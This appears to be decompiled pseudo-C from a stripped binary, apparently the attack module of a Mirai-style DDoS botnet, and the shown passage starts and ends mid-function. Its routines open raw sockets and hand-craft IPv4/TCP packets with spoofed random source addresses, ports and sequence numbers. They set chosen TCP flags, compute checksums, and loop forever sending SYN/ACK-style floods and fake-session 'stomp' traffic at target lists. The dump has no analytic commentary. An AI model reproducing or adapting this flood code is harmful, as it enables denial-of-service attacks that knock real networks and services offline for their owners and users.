  undefined1 auStack_10 [4];
  uint local_c;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return param_4;
        }
        local_c = **(uint **)(DAT_00038d30 + 0x38cd8 + DAT_00038d34);
        uVar3 = FUN_000389ec(*param_2,&local_14,auStack_10,0);
        if ((int)uVar3 == 0) {
          local_14 = 0xffffffff;
        }
        uVar1 = local_c ^ **(uint **)(DAT_00038d38 + 0x38d04 + DAT_00038d34);
        if (uVar1 != 0) {
          FUN_00038940(local_14,(int)((ulonglong)uVar3 >> 0x20),uVar1,0);
        }
        return local_14;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// ---- FUN_00012e74 @ 00012e74 ----

uint FUN_00012e74(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  ushort *puVar2;
  uint uVar3;
  
  if (param_2 < 2) {
    uVar3 = 0;
  }
  else {
    uVar3 = 0;
    puVar2 = (ushort *)((int)param_1 + (param_2 - 2 & 0xfffffffe) + 2);
    do {
      puVar1 = param_1 + 1;
      uVar3 = uVar3 + *param_1;
      param_1 = puVar1;
    } while (puVar1 != puVar2);
    param_2 = param_2 & 1;
    param_1 = puVar2;
  }
  if (param_2 == 1) {
    uVar3 = uVar3 + (byte)*param_1;
  }
  uVar3 = (uVar3 & 0xffff) + (uVar3 >> 0x10);
  return ~(uVar3 + (uVar3 >> 0x10)) & 0xffff;
}

// ---- FUN_00012ed4 @ 00012ed4 ----

uint FUN_00012ed4(int param_1,ushort *param_2,int param_3,uint param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar4;
  bool bVar5;
  ushort *puVar3;
  
  if ((int)param_4 < 2) {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    uVar1 = param_4 - 2 >> 1;
    puVar2 = param_2;
    do {
      puVar3 = puVar2 + 1;
      iVar4 = iVar4 + (uint)*puVar2;
      puVar2 = puVar3;
    } while (puVar3 != param_2 + uVar1 + 1);
    param_4 = (param_4 - 2) + uVar1 * -2;
    param_2 = param_2 + uVar1 + 1;
  }
  bVar5 = param_4 == 1;
  if (bVar5) {
    param_4 = (uint)(byte)*param_2;
  }
  if (bVar5) {
    iVar4 = iVar4 + param_4;
  }
  uVar1 = (*(uint *)(param_1 + 0xc) & 0xffff) + (*(uint *)(param_1 + 0xc) >> 0x10) + param_3 +
          (*(uint *)(param_1 + 0x10) >> 0x10) + (*(uint *)(param_1 + 0x10) & 0xffff) + iVar4 +
          (uint)*(byte *)(param_1 + 9) * 0x100;
  if ((uVar1 >> 0x10 != 0) && (uVar1 = (uVar1 >> 0x10) + (uVar1 & 0xffff), uVar1 >> 0x10 != 0)) {
    uVar1 = (uVar1 & 0xffff) + 1;
  }
  return ~uVar1 & 0xffff;
}

// ---- FUN_00012f74 @ 00012f74 ----
void FUN_00012f74(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  ushort uVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  uint uVar21;
  uint uVar22;
  undefined1 *puVar23;
  int iVar24;
  uint uVar25;
  uint uVar26;
  undefined8 uVar27;
  undefined8 uVar28;
  undefined1 *local_168;
  int local_154 [2];
  undefined2 local_14c;
  ushort local_14a;
  uint local_148;
  undefined1 auStack_13c [4];
  uint local_138;
  undefined1 auStack_12c [20];
  ushort local_118;
  byte local_10b;
  int local_2c;
  
  local_2c = *DAT_000135fc;
  iVar15 = FUN_000300c0(param_1,0x10,param_3,0);
  iVar16 = FUN_000300c0(param_1,4);
  uVar1 = FUN_00012dd8(param_3,param_4,2,0);
  uVar11 = FUN_00012dd8(param_3,param_4,3,0xffff);
  uVar2 = FUN_00012dd8(param_3,param_4,4,0x40);
  cVar3 = FUN_00012dd8(param_3,param_4,5,1);
  uVar17 = FUN_00012dd8(param_3,param_4,7,0xffff);
  bVar4 = FUN_00012dd8(param_3,param_4,0xb,0);
  bVar5 = FUN_00012dd8(param_3,param_4,0xc,1);
  bVar6 = FUN_00012dd8(param_3,param_4,0xd,1);
  bVar7 = FUN_00012dd8(param_3,param_4,0xe,0);
  bVar8 = FUN_00012dd8(param_3,param_4,0xf,0);
  bVar9 = FUN_00012dd8(param_3,param_4,0x10,0);
  iVar18 = FUN_00012dd8(param_3,param_4,0,0x300);
  cVar10 = FUN_00012dd8(param_3,param_4,1);
  iVar19 = FUN_00038790(2,3,6);
  if (iVar19 == -1) {
    do {
      FUN_0003482c(1);
    } while( true );
  }
  local_154[0] = 1;
  iVar20 = FUN_000385e0(iVar19,0,3,local_154,4);
  if (iVar20 == -1) {
    FUN_00035324(iVar19);
    do {
      FUN_0003482c(1);
    } while( true );
  }
  local_154[0] = 0;
  if (param_1 != 0) {
    do {
      while (iVar20 = FUN_00038790(2,1,0), iVar20 != -1) {
        uVar21 = FUN_000353dc(iVar20,3,0);
        FUN_000353dc(iVar20,4,uVar21 | 0x800);
        iVar24 = local_154[0] * 0x18 + param_2;
        local_14c = 2;
        if (*(byte *)(iVar24 + 0x14) < 0x20) {
          uVar22 = *(uint *)(iVar24 + 0x10);
          uVar21 = FUN_0001c3dc();
          uVar21 = (uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8 |
                   uVar22 >> 0x18) + (uVar21 >> *(sbyte *)(local_154[0] * 0x18 + param_2 + 0x14));
          local_148 = uVar21 * 0x1000000 | (uVar21 >> 8 & 0xff) << 0x10 |
                      (uVar21 >> 0x10 & 0xff) << 8 | uVar21 >> 0x18;
        }
        else {
          local_148 = *(uint *)(iVar24 + 0x10);
        }
        uVar14 = (ushort)((uVar17 & 0xff) << 8) | (ushort)(uVar17 >> 8) & 0xff;
        if ((uVar17 & 0xffff) == 0xffff) {
          uVar14 = FUN_0001c3dc();
        }
        local_14a = uVar14;
        FUN_00037fa0(iVar20,&local_14c,0x10);
        uVar27 = FUN_000330ec(0);
        do {
          local_154[1] = 0x10;
          uVar22 = FUN_00038344(iVar19,auStack_12c,0x100,0x4000,auStack_13c,local_154 + 1);
          uVar21 = local_148;
          uVar14 = local_14a;
          iVar24 = local_154[0];
          if (uVar22 == 0xffffffff) {
            if (local_2c != *DAT_000135fc) {
              FUN_00038940();
            }
            return;
          }
          if (((local_138 == local_148) && (0x28 < uVar22)) && (local_118 == local_14a)) {
            if ((local_10b & 0x12) == 0x12) {
              *(uint *)(iVar15 + local_154[0] * 0x10) = local_148;
              iVar20 = iVar15 + local_154[0] * 0x10;
              *(ushort *)(iVar20 + 0xe) = local_14a;
              uVar22 = *(uint *)(local_168 + 4);
              uVar25 = *(uint *)(local_168 + 8);
              uVar13 = *(undefined2 *)(local_168 + 2);
              uVar22 = uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8
                       | uVar22 >> 0x18;
              *(undefined2 *)(iVar20 + 0xc) = uVar13;
              uVar25 = uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8
                       | uVar25 >> 0x18;
              *(uint *)(iVar20 + 4) = uVar22;
              uVar26 = iVar18 + 0x28;
              *(uint *)(iVar20 + 8) = uVar25;
              puVar23 = (undefined1 *)FUN_0002ee64(uVar26);
              *(undefined1 **)(iVar16 + iVar24 * 4) = puVar23;
              *puVar23 = 0x45;
              uVar12 = uVar11 << 8 | uVar11 >> 8;
              puVar23[1] = uVar1;
              puVar23[8] = uVar2;
              local_168 = puVar23 + 0x14;
              *(uint *)(puVar23 + 0x10) = uVar21;
              *(undefined2 *)(puVar23 + 0x14) = uVar13;
              *(ushort *)(puVar23 + 0x16) = uVar14;
              *(ushort *)(puVar23 + 4) = uVar12;
              if (cVar3 != '\0') {
                uVar12 = 0x40;
              }
              *(undefined4 *)(puVar23 + 0xc) = DAT_0009a6e8;
              *(uint *)(puVar23 + 0x1c) = uVar22;
              *(ushort *)(puVar23 + 2) =
                   (ushort)((uVar26 & 0xff) << 8) | (ushort)(uVar26 >> 8) & 0xff;
              if (cVar3 != '\0') {
                *(ushort *)(puVar23 + 6) = uVar12;
              }
              *(ushort *)(puVar23 + 0x20) = *(ushort *)(puVar23 + 0x20) & 0xee0f | 0x1180;
              *(uint *)(puVar23 + 0x18) = uVar25;
              puVar23[9] = 6;
              uVar13 = FUN_0001c3dc();
              *(undefined2 *)(puVar23 + 0x22) = uVar13;
              puVar23[0x21] =
                   bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 |
                   (bVar5 & 1) << 4 | (bVar4 & 1) << 5 | puVar23[0x21] & 0xc0;
              FUN_0001c430(puVar23 + 0x28,iVar18);
              goto LAB_00013430;
            }
            if ((local_10b & 5) != 0) break;
          }
          uVar28 = FUN_000330ec(0);
        } while ((int)((int)((ulonglong)uVar28 >> 0x20) -
                      ((int)((ulonglong)uVar27 >> 0x20) + (uint)((uint)uVar28 < (uint)uVar27))) <
                 (int)(uint)((uint)uVar28 - (uint)uVar27 < 0xb));
        FUN_00035324(iVar20);
      }
LAB_00013430:
      local_154[0] = local_154[0] + 1;
    } while (local_154[0] < param_1);
  }
  do {
  } while (param_1 == 0);
  uVar17 = iVar18 + 0x14;
  do {
    local_154[0] = 0;
    do {
      iVar20 = *(int *)(iVar16 + local_154[0] * 4);
      if (uVar11 == 0xffff) {
        uVar13 = FUN_0001c3dc();
        *(undefined2 *)(iVar20 + 4) = uVar13;
      }
      if (cVar10 != '\0') {
        FUN_0001c430(iVar20 + 0x28,iVar18);
      }
      *(undefined2 *)(iVar20 + 10) = 0;
      uVar13 = FUN_00012e74(iVar20,0x14);
      *(undefined2 *)(iVar20 + 10) = uVar13;
      *(undefined2 *)(iVar20 + 0x24) = 0;
      iVar24 = iVar15 + local_154[0] * 0x10;
      uVar21 = *(uint *)(iVar24 + 4);
      *(uint *)(iVar20 + 0x1c) =
           (*(uint *)(iVar24 + 8) & 0xff) << 8 | *(uint *)(iVar24 + 8) >> 8 & 0xff;
      *(uint *)(iVar24 + 4) = uVar21 + 1;
      *(uint *)(iVar20 + 0x18) = (uVar21 & 0xff) << 8 | uVar21 >> 8 & 0xff;
      uVar13 = FUN_00012ed4(iVar20,iVar20 + 0x14,(uVar17 & 0xff) << 8 | (uVar17 & 0xffff) >> 8,
                            uVar17);
      *(undefined2 *)(iVar20 + 0x24) = uVar13;
      iVar24 = local_154[0] * 0x18 + param_2;
      *(undefined2 *)(iVar24 + 2) = *(undefined2 *)(iVar20 + 0x16);
      FUN_000384fc(iVar19,iVar20,iVar18 + 0x28,0x4000,iVar24,0x10);
      local_154[0] = local_154[0] + 1;
    } while (local_154[0] < param_1);
  } while( true );
}

// ---- FUN_00013600 @ 00013600 ----
void FUN_00013600(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined4 uVar3;
  int *piVar4;
  int iVar5;
  uint *puVar6;
  uint *puVar7;
  uint uVar8;
  bool bVar9;
  undefined8 uVar10;
  int local_2fb8 [7];
  undefined2 local_2f9c;
  ushort local_2f9a;
  undefined4 local_2f98;
  uint auStack_2f8c [32];
  uint local_2f0c [3000];
  uint local_2c [2];
  
  local_2c[0] = *DAT_00013920;
  uVar1 = FUN_00012dd8(param_3,param_4,0,0x200);
  uVar1 = uVar1 & 0xffff;
  uVar2 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar3 = FUN_0002ee64(uVar1);
  local_2f98 = *(undefined4 *)(param_2 + 0x10);
  local_2f9a = (ushort)((uVar2 & 0xff) << 8) | (ushort)(uVar2 >> 8) & 0xff;
  local_2f9c = 2;
  FUN_0003887c(uVar3,0,uVar1,uVar1);
  puVar6 = local_2f0c;
  do {
    puVar6[2] = 0;
    *puVar6 = 0xffffffff;
    puVar6[1] = 0;
    puVar6 = puVar6 + 3;
  } while (puVar6 != local_2c);
LAB_000136d0:
  do {
    local_2fb8[0] = 0;
    local_2fb8[1] = 4;
    puVar6 = local_2f0c;
    do {
      while (uVar2 = puVar6[1], uVar2 == 1) {
        FUN_00031a70(auStack_2f8c,0,0x80);
        uVar2 = *puVar6;
        iVar5 = FUN_000387b0(uVar2);
        local_2fb8[4] = 10;
        local_2fb8[5] = 0;
        local_2fb8[2] = 0;
        local_2fb8[3] = 0;
        auStack_2f8c[iVar5] = auStack_2f8c[iVar5] | 1 << (uVar2 & 0x1f);
        iVar5 = FUN_00037220(uVar2 + 1,0,auStack_2f8c,0,local_2fb8 + 2);
        if (iVar5 == 1) {
          FUN_00038090(uVar2,1,4,local_2fb8,local_2fb8 + 1);
          if (local_2fb8[0] == 0) {
            puVar6[1] = 2;
            goto LAB_00013774;
          }
        }
        else {
          if (iVar5 == -1) {
            FUN_00035324(uVar2);
            uVar8 = 5;
            puVar6[1] = 0;
            puVar6[2] = 0;
          }
          else {
            uVar8 = puVar6[2] + 5;
          }
          uVar10 = FUN_000330ec(0);
          iVar5 = (int)((ulonglong)uVar10 >> 0x20);
          bVar9 = uVar8 < (uint)uVar10;
          if (0 < (int)(iVar5 + (uint)bVar9) == SBORROW4(-iVar5,(uint)bVar9)) goto LAB_00013774;
        }
LAB_00013820:
        puVar7 = puVar6 + 3;
        FUN_00035324(uVar2);
        puVar6[1] = 0;
        puVar6[2] = 0;
        puVar6 = puVar7;
        if (puVar7 == local_2c) goto LAB_000136d0;
      }
      if (uVar2 == 2) {
        if (uVar1 == 1) {
          iVar5 = thunk_FUN_0002257c();
          uVar1 = iVar5 % 400 + 500U & 0xffff;
        }
        FUN_0001c430(uVar3,uVar1);
        uVar2 = *puVar6;
        iVar5 = FUN_00038424(uVar2,uVar3,uVar1,0x4000);
        if ((iVar5 == -1) && (piVar4 = (int *)FUN_0002165c(), *piVar4 != 0xb)) goto LAB_00013820;
      }
      else if (uVar2 == 0) {
        uVar2 = FUN_00038790(2,1,0);
        *puVar6 = uVar2;
        if (uVar2 != 0xffffffff) {
          uVar8 = FUN_000353dc(uVar2,3,0);
          FUN_000353dc(uVar2,4,uVar8 | 0x800);
          piVar4 = (int *)FUN_0002165c();
          *piVar4 = 0;
          iVar5 = FUN_00037fa0(uVar2,&local_2f9c,0x10);
          if ((iVar5 == -1) && (*piVar4 == 0x73)) {
            puVar6[1] = 1;
            uVar2 = FUN_000330ec(0);
            puVar6[2] = uVar2;
          }
          else {
            FUN_00035324(uVar2);
            puVar6[2] = 0;
          }
        }
      }
LAB_00013774:
      puVar6 = puVar6 + 3;
    } while (puVar6 != local_2c);
  } while( true );
}

// ---- FUN_00013924 @ 00013924 ----
void FUN_00013924(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  undefined1 *puVar20;
  uint uVar21;
  undefined4 uVar22;
  uint uVar23;
  int iVar24;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_00013eb8;
  iVar14 = FUN_000300c0(param_1,4,param_3,0);
  uVar1 = FUN_00012dd8(param_3,param_4,2,0);
  uVar4 = FUN_00012dd8(param_3,param_4,3,0xffff);
  uVar2 = FUN_00012dd8(param_3,param_4,4,0x40);
  cVar3 = FUN_00012dd8(param_3,param_4,5,1);
  uVar5 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar6 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar15 = FUN_00012dd8(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_00012dd8(param_3,param_4,0x12,0);
  uVar7 = FUN_00012dd8(param_3,param_4,0xb,0);
  uVar8 = FUN_00012dd8(param_3,param_4,0xc,0);
  uVar9 = FUN_00012dd8(param_3,param_4,0xd,0);
  uVar10 = FUN_00012dd8(param_3,param_4,0xe,0);
  uVar11 = FUN_00012dd8(param_3,param_4,0xf,1);
  uVar12 = FUN_00012dd8(param_3,param_4,0x10,0);
  iVar17 = FUN_00012e28(param_3,param_4,0x19,DAT_0009a6e8);
  iVar18 = FUN_00038790(2,3,6);
  if (iVar18 != -1) {
    local_30 = 1;
    iVar19 = FUN_000385e0(iVar18,0,3,&local_30,4);
    if (iVar19 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        do {
          iVar19 = local_30;
          puVar20 = (undefined1 *)FUN_000300c0(0x80,1);
          *puVar20 = 0x45;
          *(undefined2 *)(puVar20 + 2) = 0x3c00;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar20 + 6) = 0x40;
          }
          *(undefined1 **)(iVar14 + iVar19 * 4) = puVar20;
          puVar20[1] = uVar1;
          *(ushort *)(puVar20 + 4) = uVar4 << 8 | uVar4 >> 8;
          uVar22 = *(undefined4 *)(iVar19 * 0x18 + param_2 + 0x10);
          puVar20[8] = uVar2;
          *(int *)(puVar20 + 0xc) = iVar17;
          *(undefined4 *)(puVar20 + 0x10) = uVar22;
          *(ushort *)(puVar20 + 0x14) = uVar5 << 8 | uVar5 >> 8;
          *(ushort *)(puVar20 + 0x16) = uVar6 << 8 | uVar6 >> 8;
          *(uint *)(puVar20 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
          *(ushort *)(puVar20 + 0x20) =
               (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 |
               (uVar9 & 1) << 0xb | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
               *(ushort *)(puVar20 + 0x20) & 0xc00f;
          puVar20[9] = 6;
          *(undefined2 *)(puVar20 + 0x28) = 0x402;
          uVar21 = FUN_0001c3dc();
          *(undefined4 *)(puVar20 + 0x2c) = 0xa080204;
          uVar21 = (uVar21 & 0xf) + 0x578;
          *(ushort *)(puVar20 + 0x2a) = (ushort)((uVar21 & 0xff) << 8) | (ushort)(uVar21 >> 8);
          uVar22 = FUN_0001c3dc();
          *(undefined4 *)(puVar20 + 0x30) = uVar22;
          local_30 = local_30 + 1;
          *(undefined4 *)(puVar20 + 0x38) = 0x6030301;
          *(undefined4 *)(puVar20 + 0x34) = 0;
        } while (local_30 < param_1);
      }
      do {
      } while (param_1 == 0);
      do {
        local_30 = 0;
        do {
          iVar19 = local_30 * 0x18 + param_2;
          iVar24 = *(int *)(iVar14 + local_30 * 4);
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar19 + 0x10);
            uVar21 = FUN_0001c3dc();
            uVar21 = (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18) + (uVar21 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)(iVar24 + 0x10) =
                 uVar21 * 0x1000000 | (uVar21 >> 8 & 0xff) << 0x10 | (uVar21 >> 0x10 & 0xff) << 8 |
                 uVar21 >> 0x18;
          }
          if (iVar17 == -1) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0xc) = uVar22;
          }
          if (uVar4 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0x18) = uVar22;
          }
          if (iVar16 == 0xffff) {
            uVar22 = FUN_0001c3dc();
            *(undefined4 *)(iVar24 + 0x1c) = uVar22;
          }
          if ((uVar7 & 0xff) != 0) {
            uVar13 = FUN_0001c3dc();
            *(undefined2 *)(iVar24 + 0x26) = uVar13;
          }
          *(undefined2 *)(iVar24 + 10) = 0;
          uVar13 = FUN_00012e74(iVar24,0x14);
          *(undefined2 *)(iVar24 + 10) = uVar13;
          *(undefined2 *)(iVar24 + 0x24) = 0;
          uVar13 = FUN_00012ed4(iVar24,iVar24 + 0x14,0x2800,0x28);
          *(undefined2 *)(iVar24 + 0x24) = uVar13;
          iVar19 = local_30 * 0x18 + param_2;
          *(undefined2 *)(iVar19 + 2) = *(undefined2 *)(iVar24 + 0x16);
          FUN_000384fc(iVar18,iVar24,0x3c,0x4000,iVar19,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < param_1);
      } while( true );
    }
    FUN_00035324(iVar18);
  }
  if (local_2c != *DAT_00013eb8) {
    FUN_00038940();
  }
  return;
}

// ---- FUN_00013ebc @ 00013ebc ----
void FUN_00013ebc(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  int iVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  undefined1 *puVar22;
  uint uVar23;
  undefined4 uVar24;
  uint uVar25;
  uint uVar26;
  int iVar27;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000144b8;
  iVar15 = FUN_000300c0(param_1,4,param_3,0);
  uVar1 = FUN_00012dd8(param_3,param_4,2,0);
  uVar5 = FUN_00012dd8(param_3,param_4,3,0xffff);
  uVar2 = FUN_00012dd8(param_3,param_4,4,0x40);
  cVar3 = FUN_00012dd8(param_3,param_4,5,0);
  uVar6 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar7 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar16 = FUN_00012dd8(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_00012dd8(param_3,param_4,0x12,0xffff);
  uVar8 = FUN_00012dd8(param_3,param_4,0xb,0);
  uVar9 = FUN_00012dd8(param_3,param_4,0xc,1);
  uVar10 = FUN_00012dd8(param_3,param_4,0xd,0);
  uVar11 = FUN_00012dd8(param_3,param_4,0xe,0);
  uVar12 = FUN_00012dd8(param_3,param_4,0xf,0);
  uVar13 = FUN_00012dd8(param_3,param_4,0x10,0);
  uVar18 = FUN_00012dd8(param_3,param_4,0,0x200);
  cVar4 = FUN_00012dd8(param_3,param_4,1);
  iVar19 = FUN_00012e28(param_3,param_4,0x19,DAT_0009a6e8);
  iVar20 = FUN_00038790(2,3,6);
  if (iVar20 != -1) {
    local_30 = 1;
    iVar21 = FUN_000385e0(iVar20,0,3,&local_30,4);
    if (iVar21 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        uVar25 = (uVar18 & 0xffff) + 0x28;
        do {
          iVar21 = local_30;
          puVar22 = (undefined1 *)FUN_000300c0(0x5e6,1);
          *(undefined1 **)(iVar15 + iVar21 * 4) = puVar22;
          *puVar22 = 0x45;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar22 + 6) = 0x40;
          }
          *(ushort *)(puVar22 + 2) = (ushort)((uVar25 & 0xff) << 8) | (ushort)(uVar25 >> 8) & 0xff;
          *(ushort *)(puVar22 + 4) = uVar5 << 8 | uVar5 >> 8;
          *(int *)(puVar22 + 0xc) = iVar19;
          uVar24 = *(undefined4 *)(iVar21 * 0x18 + param_2 + 0x10);
          *(ushort *)(puVar22 + 0x14) = uVar6 << 8 | uVar6 >> 8;
          *(ushort *)(puVar22 + 0x16) = uVar7 << 8 | uVar7 >> 8;
          *(undefined4 *)(puVar22 + 0x10) = uVar24;
          *(uint *)(puVar22 + 0x18) = (uVar16 & 0xff) << 8 | uVar16 >> 8 & 0xff;
          puVar22[1] = uVar1;
          puVar22[8] = uVar2;
          *(ushort *)(puVar22 + 0x20) =
               (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 |
               (uVar10 & 1) << 0xb | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
               *(ushort *)(puVar22 + 0x20) & 0xc00f;
          puVar22[9] = 6;
          uVar14 = FUN_0001c3dc();
          *(undefined2 *)(puVar22 + 0x22) = uVar14;
          if ((uVar10 & 0xff) != 0) {
            puVar22[0x21] = puVar22[0x21] | 8;
          }
          FUN_0001c430(puVar22 + 0x28,uVar18);
          local_30 = local_30 + 1;
        } while (local_30 < param_1);
      }
      uVar25 = (uVar18 & 0xffff) + 0x14;
      do {
      } while (param_1 == 0);
      do {
        local_30 = 0;
        do {
          iVar21 = local_30 * 0x18 + param_2;
          iVar27 = *(int *)(iVar15 + local_30 * 4);
          if (*(byte *)(iVar21 + 0x14) < 0x20) {
            uVar26 = *(uint *)(iVar21 + 0x10);
            uVar23 = FUN_0001c3dc();
            uVar23 = (uVar26 << 0x18 | (uVar26 >> 8 & 0xff) << 0x10 | (uVar26 >> 0x10 & 0xff) << 8 |
                     uVar26 >> 0x18) + (uVar23 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)(iVar27 + 0x10) =
                 uVar23 * 0x1000000 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                 uVar23 >> 0x18;
          }
          if (iVar19 == -1) {
            uVar24 = FUN_0001c3dc();
            *(undefined4 *)(iVar27 + 0xc) = uVar24;
          }
          if (uVar5 == 0xffff) {
            uVar14 = FUN_0001c3dc();
            *(undefined2 *)(iVar27 + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = FUN_0001c3dc();
            *(undefined2 *)(iVar27 + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = FUN_0001c3dc();
            *(undefined2 *)(iVar27 + 0x16) = uVar14;
          }
          if (uVar16 == 0xffff) {
            uVar24 = FUN_0001c3dc();
            *(undefined4 *)(iVar27 + 0x18) = uVar24;
          }
          if (iVar17 == 0xffff) {
            uVar24 = FUN_0001c3dc();
            *(undefined4 *)(iVar27 + 0x1c) = uVar24;
          }
          if (cVar4 != '\0') {
            FUN_0001c430(iVar27 + 0x28,uVar18);
          }
          *(undefined2 *)(iVar27 + 10) = 0;
          uVar14 = FUN_00012e74(iVar27,0x14);
          *(undefined2 *)(iVar27 + 10) = uVar14;
          *(undefined2 *)(iVar27 + 0x24) = 0;
          uVar14 = FUN_00012ed4(iVar27,iVar27 + 0x14,
                                (ushort)((uVar25 & 0xff) << 8) | (ushort)(uVar25 >> 8) & 0xff,
                                uVar18 + 0x14);
          *(undefined2 *)(iVar27 + 0x24) = uVar14;
          iVar21 = local_30 * 0x18 + param_2;
          *(undefined2 *)(iVar21 + 2) = *(undefined2 *)(iVar27 + 0x16);
          FUN_000384fc(iVar20,iVar27,uVar18 + 0x28,0x4000,iVar21,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < param_1);
      } while( true );
    }
    FUN_00035324(iVar20);
  }
  if (local_2c != *DAT_000144b8) {
    FUN_00038940();
  }
  return;
}

// ---- FUN_000144c0 @ 000144c0 ----

void FUN_000144c0(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int *piVar12;
  undefined4 *puVar13;
  ushort local_5c;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c;
  
  local_2c = *DAT_00014738;
  puVar5 = (undefined4 *)FUN_000300c0(param_1,4,param_3,0);
  iVar6 = FUN_000300c0(param_1,4);
  uVar2 = FUN_00012dd8(param_3,param_4,7,0xffff);
  uVar3 = FUN_00012dd8(param_3,param_4,6,0xffff);
  uVar4 = FUN_00012dd8(param_3,param_4,0,999);
  cVar1 = FUN_00012dd8(param_3,param_4,1);
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  if (uVar3 == 0xffff) {
    local_5c = FUN_0001c3dc();
  }
  else {
    local_5c = uVar3 << 8 | uVar3 >> 8;
  }
  puVar13 = puVar5 + -1;
  if (param_1 != 0) {
    iVar11 = 0;
    piVar12 = (int *)(iVar6 + -4);
    do {
      thunk_FUN_0002257c();
      uVar7 = FUN_000300c0(0xffff,1);
      puVar13 = puVar13 + 1;
      *puVar13 = uVar7;
      uVar3 = uVar2 << 8 | uVar2 >> 8;
      if (uVar2 == 0xffff) {
        uVar3 = FUN_0001c3dc();
      }
      *(ushort *)(param_2 + 2) = uVar3;
      iVar8 = FUN_00038790(2,2,0);
      piVar12 = piVar12 + 1;
      *piVar12 = iVar8;
      if (iVar8 == -1) {
        if (local_2c == *DAT_00014738) {
          return;
        }
        FUN_00038940();
      }
      local_3c = CONCAT22(local_5c,2);
      local_38 = 0;
      FUN_00037f80(iVar8,&local_3c,0x10);
      if (*(byte *)(param_2 + 0x14) < 0x20) {
        uVar10 = *(uint *)(param_2 + 0x10);
        uVar9 = FUN_0001c3dc();
